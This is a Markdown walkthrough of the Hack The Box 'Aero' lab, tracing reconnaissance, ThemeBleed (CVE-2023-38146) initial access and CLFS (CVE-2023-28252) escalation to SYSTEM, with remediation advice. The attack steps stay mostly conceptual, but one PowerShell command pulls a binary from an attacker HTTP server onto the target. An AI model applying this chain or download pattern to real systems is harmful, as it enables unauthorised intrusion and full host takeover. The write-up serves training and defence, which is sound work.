# Aero — Hack The Box Walkthrough

A walkthrough of the **Aero** machine on Hack The Box, covering Windows web-service reconnaissance, IIS application enumeration, analysis of the Aero Theme Hub upload functionality, initial access through the ThemeBleed vulnerability (**CVE-2023-38146**), and local privilege escalation through the Windows Common Log File System vulnerability (**CVE-2023-28252**).

The initial Nmap scan identifies a Windows host exposing Microsoft IIS on TCP port 80. The web application, Aero Theme Hub, presents itself as a Windows 11 theme repository and provides a custom theme upload form. The upload workflow is the key entry point: uploaded theme files are processed by the host, creating an opportunity to investigate Windows theme handling.

The initial foothold is achieved by abusing ThemeBleed, a race-condition vulnerability in Windows theme handling. The exploit uses a theme and a staged SMB response to take advantage of the difference between signature verification and DLL loading. This results in code execution as `aero\sam.emerson`.

For privilege escalation, the foothold reveals a document describing CVE-2023-28252 and the Windows patch level. The vulnerability affects the Windows Common Log File System (CLFS) and can be used for local privilege escalation on an unpatched system. The report's referenced walkthrough uses a compiled proof of concept to obtain a SYSTEM-level context and retrieve the root flag.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable Hack The Box lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, callback addresses, and flags are lab-specific. The original DOCX contains only three screenshots (reconnaissance and web application enumeration); no shell or flag screenshots were included in that source file. Those stages are documented using the linked technical reference rather than fabricated screenshots.

## Machine Information

| Property | Details |
|---|---|
| Platform | Hack The Box |
| Machine | Aero |
| Difficulty | Medium |
| Operating System | Windows 11 Pro N |
| Hostname | `AERO` |
| Domain / Workgroup | `WORKGROUP` |
| Target IP in original DOCX | `10.129.229.128` (HTB instance IP; changes per session) |
| Primary Service | Microsoft IIS 10.0 |
| Web Application | Aero Theme Hub |
| Initial Access | ThemeBleed — CVE-2023-38146 |
| Initial User | `aero\sam.emerson` |
| Privilege Escalation | Windows CLFS — CVE-2023-28252 |
| Final Access | `NT AUTHORITY\SYSTEM` |

## Scope

The assessment covers TCP service discovery, IIS and web application enumeration, directory discovery, analysis of the custom theme upload workflow, Windows theme processing, ThemeBleed exploitation in the lab, foothold verification, Windows patch-level enumeration, CVE-2023-28252 analysis, and local privilege escalation to SYSTEM.

## Objectives

- Identify the exposed services and operating system.
- Enumerate the IIS-hosted Aero Theme Hub.
- Review the custom `.theme` and `.themepack` upload functionality.
- Understand how uploaded themes are processed by the Windows host.
- Investigate ThemeBleed (CVE-2023-38146).
- Obtain an initial shell as `sam.emerson`.
- Retrieve the user flag.
- Enumerate the user's Documents directory and inspect the CVE-2023-28252 summary.
- Verify the Windows version and patch level.
- Investigate the Windows CLFS vulnerability (CVE-2023-28252).
- Obtain SYSTEM-level access in the lab.
- Retrieve the root flag.

## Skills & Tools

`Nmap` · `IIS` · `HTTP Enumeration` · `feroxbuster` · `Windows Themes` · `ThemeBleed` · `CVE-2023-38146` · `SMB` · `Visual Studio` · `C++ DLL` · `Netcat` · `PowerShell` · `Windows Patch Enumeration` · `CLFS` · `CVE-2023-28252`

## Attack Path

```text
Nmap reconnaissance
        |
        v
IIS 10.0 discovered on TCP/80
        |
        v
Aero Theme Hub enumeration
        |
        v
Custom theme upload functionality
        |
        v
Theme processing behavior identified
        |
        v
ThemeBleed — CVE-2023-38146
        |
        v
Initial shell as aero\sam.emerson
        |
        v
Retrieve user.txt
        |
        v
Enumerate Documents and patch level
        |
        v
CVE-2023-28252 summary discovered
        |
        v
Windows CLFS vulnerability
        |
        v
Local privilege escalation
        |
        v
NT AUTHORITY\SYSTEM
        |
        v
Retrieve root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan:

```bash
nmap -p- -T4 -A <TARGET_IP>
```

The original scan identifies a single exposed TCP service: HTTP on port 80. Service detection reports Microsoft IIS 10.0 and the page title `Aero Theme Hub`.

A focused scan can confirm the service details:

```bash
nmap -p 80 -sC -sV <TARGET_IP>
```

The host is identified as a Windows system. The original DOCX records target address `10.129.229.128`; replace it with the address assigned to your current HTB instance.

![Aero walkthrough evidence 01 — Nmap scan](assets/aero-stage-01.png)

### 2. Enumerate the Web Application

Browse to:

```text
http://<TARGET_IP>/
```

The page is branded as **AERO** and describes itself as a free, community-driven Windows 11 theme repository. The application provides navigation for browsing themes and a custom theme upload feature.

The second screenshot in the original DOCX shows the Aero landing page, including its Windows 11 theme branding.

![Aero walkthrough evidence 02 — Aero Theme Hub landing page](assets/aero-stage-02.png)

### 3. Inspect the Custom Theme Upload Form

The upload interface accepts Windows theme-related file types, including `.theme` and `.themepack`. The original evidence shows the upload form with a file picker and an **Upload File** control.

This behavior is important because Windows theme files can reference style resources that are subsequently processed by Windows. The application indicates that uploaded themes are tested, so the next step is to understand the theme-processing behavior rather than treating the upload as passive file storage.

![Aero walkthrough evidence 03 — Custom theme upload form](assets/aero-stage-03.png)

### 4. Enumerate Web Content

The external technical walkthrough identifies `/home` as another route to the main application page and demonstrates content discovery with Feroxbuster.

Example enumeration command:

```bash
feroxbuster \
  -u http://<TARGET_IP> \
  -w <LOWERCASE_DIRECTORY_WORDLIST>
```

The scan identifies the root page and `/home`. IIS is case-insensitive, so a lowercase wordlist is useful for this target.

### 5. Understand ThemeBleed — CVE-2023-38146

The initial access path is ThemeBleed, tracked as **CVE-2023-38146**. The vulnerability affects Windows theme handling and involves a race condition between the validation of a referenced style DLL and the later loading of that DLL.

At a high level, the exploit chain involves:

1. A crafted Windows theme referencing a remote style resource.
2. A staged SMB service that responds differently to the verification and loading requests.
3. A legitimate signed file being returned during signature verification.
4. A different, attacker-controlled DLL being supplied when the theme loader subsequently loads the file.
5. Execution of the DLL's exported theme verification function.

The important security issue is the time-of-check/time-of-use gap: the object validated is not necessarily the same content later loaded.

The vulnerability was addressed by Microsoft's September 2023 security updates. The lab machine is intended to demonstrate the vulnerable behavior.

Reference: [Microsoft Security Update Guide — CVE-2023-38146](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-38146)

### 6. Prepare the ThemeBleed Lab Workflow

The referenced walkthrough uses the ThemeBleed proof of concept and a custom DLL. The DLL exports the function expected by the theme-loading process, `VerifyThemeVersion`.

The exploit's stages are conceptually:

- **Stage 1:** A style file with the required theme version behavior.
- **Stage 2:** A legitimate signed style file used to satisfy the verification step.
- **Stage 3:** The DLL that is loaded after the verification stage.

The DLL is built for the expected Windows architecture and exports the required function. The referenced article documents the Visual Studio project setup and the interaction with the ThemeBleed proof of concept.

For the exact lab implementation and screenshots of the build process, see the linked reference in the References section. The uploaded DOCX does not contain screenshots of the DLL build or ThemeBleed server stages.

### 7. Trigger Theme Processing and Obtain the Initial Shell

Once the ThemeBleed lab components are prepared, the theme is uploaded through the Aero Theme Hub. The host's theme-processing workflow opens the uploaded theme and triggers the vulnerable Windows theme-loading sequence.

The resulting initial shell runs as:

```text
aero\sam.emerson
```

Verify the current identity:

```cmd
whoami
```

The external walkthrough documents the successful callback and user context. The original DOCX does not include a screenshot of the callback shell.

### 8. Retrieve the User Flag

The user flag is stored on the foothold user's Desktop:

```cmd
cd C:\Users\sam.emerson\Desktop
type user.txt
```

The original DOCX labels the user-flag stage but does not include the actual flag output or a screenshot. Keep the flag value in your private lab notes rather than adding it to a public repository.

## Privilege Escalation

### 9. Enumerate the User's Documents Directory

After obtaining the initial shell, inspect the user's Documents directory:

```powershell
cd C:\Users\sam.emerson\Documents
dir
```

The referenced walkthrough identifies two files of interest:

```text
CVE-2023-28252_Summary.pdf
watchdog.ps1
```

The PDF contains information about the Windows CLFS vulnerability. The PowerShell script is associated with the application's theme-processing workflow.

### 10. Inspect the CVE-2023-28252 Summary

The report retrieves the PDF for local review. In the referenced walkthrough, the file is transferred by converting its contents to Base64 in PowerShell and decoding the output on the attacking machine.

The PDF points to **CVE-2023-28252**, a Windows Common Log File System (CLFS) vulnerability that can allow local privilege escalation.

### 11. Verify the Windows Version and Patch Level

Run:

```cmd
systeminfo
```

The referenced walkthrough identifies the host as:

```text
Microsoft Windows 11 Pro N
Version 10.0.22000
Build 22000
```

The system's installed hotfix list is then compared with Microsoft's security update information. The reference notes that the security update associated with CVE-2023-28252 is absent from the machine.

Patch-level verification is important: exploitability should be established from the actual OS build and installed updates, not inferred only from the presence of a vulnerability summary document.

Reference: [Microsoft Security Update Guide — CVE-2023-28252](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-28252)

### 12. Understand the CLFS Privilege-Escalation Path

CVE-2023-28252 affects the Windows Common Log File System driver. The referenced proof of concept demonstrates a kernel-level privilege escalation path that obtains the SYSTEM security context.

The reference uses a Visual Studio project from Fortra's proof-of-concept repository. The project is built for the target environment and transferred to the lab host for execution.

For safety and reproducibility, use the vendor/researcher project and its documentation rather than copying an unverified binary into another environment.

Reference: [Fortra — CVE-2023-28252 proof of concept](https://github.com/fortra/CVE-2023-28252)

### 13. Transfer and Execute the Lab Proof of Concept

The referenced walkthrough transfers the compiled proof-of-concept executable to the user's Documents directory using a temporary HTTP server and PowerShell download functionality.

Example file-transfer pattern:

On the attacking machine:

```bash
python3 -m http.server 8000
```

On the authorised lab host:

```powershell
Invoke-WebRequest `
  -Uri http://<ATTACKER_IP>:8000/<LAB_BINARY> `
  -OutFile <LAB_BINARY>
```

The reference then executes the compiled CLFS proof of concept. Successful exploitation results in a SYSTEM-level security context. The original DOCX does not contain a screenshot of the binary transfer, exploit output, or SYSTEM callback.

### 14. Verify SYSTEM Access

Verify the resulting identity:

```cmd
whoami
```

Expected security context:

```text
nt authority\system
```

This confirms that the local privilege-escalation stage succeeded.

### 15. Retrieve the Root Flag

The root flag is stored on the Administrator Desktop:

```powershell
cd C:\Users\Administrator\Desktop
type root.txt
```

The original DOCX includes a heading for the root flag but does not include its value or a screenshot of the final shell. The flag is therefore not reproduced here.

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| IIS-hosted theme upload functionality | Medium | Exposes a file-processing workflow that requires careful validation |
| ThemeBleed — CVE-2023-38146 | Critical | Enables remote code execution through vulnerable Windows theme handling |
| Unpatched Windows CLFS vulnerability — CVE-2023-28252 | Critical | Enables local privilege escalation to SYSTEM |
| Initial foothold as `sam.emerson` | High | Provides an authenticated Windows user context |
| SYSTEM-level access | Critical | Demonstrates full compromise of the host |

## Remediation Recommendations

- Apply Microsoft's security updates addressing CVE-2023-38146 and CVE-2023-28252.
- Maintain an accurate Windows patch inventory and verify update installation.
- Do not process untrusted Windows theme files on production systems.
- Restrict and validate uploaded file types using content inspection, not filename extensions alone.
- Store uploaded files outside executable or automatically processed directories.
- Do not automatically open or execute user-uploaded theme files.
- Run file-processing services with least privilege and isolate them from sensitive host resources.
- Monitor unusual SMB connections initiated by theme-processing workflows.
- Monitor DLL loading from remote shares and unexpected theme-related module activity.
- Monitor CLFS-related exploitation indicators and suspicious kernel-level privilege transitions.
- Use endpoint detection and response controls to detect abnormal process creation and privilege changes.
- Remove unnecessary local administrative privileges and apply application-control policies.
- Review the theme watchdog workflow and ensure file creation cannot trigger unsafe execution.

## References

- [Hack The Box — Aero](https://www.hackthebox.com/)
- [0xdf — HTB: Aero](https://0xdf.gitlab.io/2023/09/28/htb-aero.html)
- [Microsoft Security Update Guide — CVE-2023-38146 (ThemeBleed)](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-38146)
- [Microsoft Security Update Guide — CVE-2023-28252 (CLFS)](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-28252)
- [Fortra — CVE-2023-28252 proof of concept](https://github.com/fortra/CVE-2023-28252)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Feroxbuster](https://github.com/epi052/feroxbuster)

---

*All 3 screenshots from the original DOCX are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and preserve their original order: (1) Nmap scan showing IIS 10.0 on TCP/80 and the Aero Theme Hub title; (2) Aero Theme Hub landing page; and (3) custom theme upload form. The source DOCX contains no screenshots for the ThemeBleed shell, user flag, CLFS exploit, SYSTEM shell, or root flag. Those later stages are described from the linked 0xdf technical walkthrough and are not represented by invented images. Replace the target IP with the address assigned to your current HTB instance.*
